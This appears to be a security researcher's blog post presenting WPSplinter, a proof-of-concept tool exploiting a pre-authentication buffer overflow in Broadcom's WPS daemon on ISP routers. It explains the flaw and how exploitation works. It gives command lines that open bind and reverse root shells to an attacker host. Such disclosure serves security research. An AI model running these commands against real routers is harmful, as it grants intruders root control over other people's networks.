---
layout: post
title: WPSplinter PoC - Rooting my router over the air
categories: [Red Team, Tools]
excerpt_separator: <!--more-->
---

I developed an exploit for a pre-auth RCE vulnerability in a router widely deployed by Spanish ISPs. With just a WiFi adapter in monitor mode (no password, no PIN) it delivers a root shell.

<!--more-->

After making it work, I phoned my ISP and they sent me a newer version :)

Repository: [https://github.com/ricardojoserf/WPSplinter](https://github.com/ricardojoserf/WPSplinter)

<br>


## About the vulnerability

WPSplinter is a pre-authentication RCE over WiFi against Broadcom-based routers, built on vulnerability research by [Quentin Kaiser](https://github.com/qkaiser).

Broadcom's `wps_monitor` daemon has a buffer overflow in its EAP-WSC fragment reassembly: it copies data into a fixed 2048-byte buffer but validates against the attacker-controlled 16-bit `declared_len` instead of the real buffer size.

Setting `declared_len = 0xFFFF` bypasses the check, and a second fragment overwrites function pointers. Because the bug is reachable pre-authentication, an attacker within WiFi range gets root code execution without the PIN or any password.

<br>


## Usage

```
sudo python3 WPSplinter.py -i <interface> --mode <analyze|check|rce> [options]
```

| Mode | Description |
|---|---|
| analyze | Scan all nearby networks and check every WPS-enabled AP     |
| check | Non-destructive vulnerability check against one AP |
| rce | Exploit - deliver shellcode to the target |

RCE options:

- Bind shell with `--bindport <PORT>`.

- Reverse shell with `--lhost <IP> --lport <PORT>`.

- Default (no parameters): Create file `/tmp/wpspwn` on the router.


<br>

## Examples

Scan and check all nearby networks:

```bash
sudo python3 WPSplinter.py -i wlan0mon --mode analyze
```

Check one AP by SSID (-s) or BSSID (-b):

```bash
sudo python3 WPSplinter.py -i wlan0mon -s vulnerable --mode check
```


<img src="https://raw.githubusercontent.com/ricardojoserf/ricardojoserf.github.io/refs/heads/master/images/wpssplinter/check.png" width="570">


Bind shell:

```bash
sudo python3 WPSplinter.py -i wlan0mon -s vulnerable --mode rce --bindport 1337
```

Reverse shell:

```bash
sudo python3 WPSplinter.py -i wlan0mon -s vulnerable --mode rce --lhost 192.168.1.40 --lport 443
```


<img src="https://raw.githubusercontent.com/ricardojoserf/ricardojoserf.github.io/refs/heads/master/images/wpssplinter/reversa0.png" width="570">

<img src="https://raw.githubusercontent.com/ricardojoserf/ricardojoserf.github.io/refs/heads/master/images/wpssplinter/reversa1.png" width="570">


<br>

## Requirements

- Linux with a WiFi adapter supporting monitor mode and frame injection

- Python 3 + Scapy


<br>

## Target

Developed and tested against MitraStar GPT-2541GNAC after a factory reset. 

Other routers running the same Broadcom `wps_monitor` binary may be exploitable with this same tool: the overflow and struct layout are specific to the binary, not the router model.


<br>

## How it works

1. Scan: Finds the target AP by BSSID or SSID (hopping across channels 1 to 13 in the 2,4 GHz band).

2. Handshake: Authenticates and associates to the AP with a WPS Information Element, then initiates an EAP-WSC session (EAPOL-Start → EAP-Identity → WSC_Start).

3. Check: Sends a single fragment declaring `declared_len = 0xFFFF`. If the AP replies with FRAG_ACK, the bounds check is bypassed and the vulnerability is confirmed.

4. RCE: Sends two fragments: the first carries shellcode + fake structs inside the buffer; the second overflows past the buffer to overwrite a function pointer with the shellcode address. The next EAP event triggers execution as root.

Shellcodes are MIPS32 BE and use `fork()` so the parent `wps_monitor` exits cleanly while the child runs the payload (reverse shell, bind shell or file creation proof).


<br>

## Disclaimer

Only use against devices you own or have explicit written permission to test. 

This is a buffer overflow so it might crash the `wps_monitor` service if the binary is different, then you would need to restart the device.


<br>

## Credits

- Vulnerability reported by [Quentin Kaiser](https://github.com/qkaiser).

- Affected devices: [https://qkaiser.github.io/broadcom-wps/](https://qkaiser.github.io/broadcom-wps/).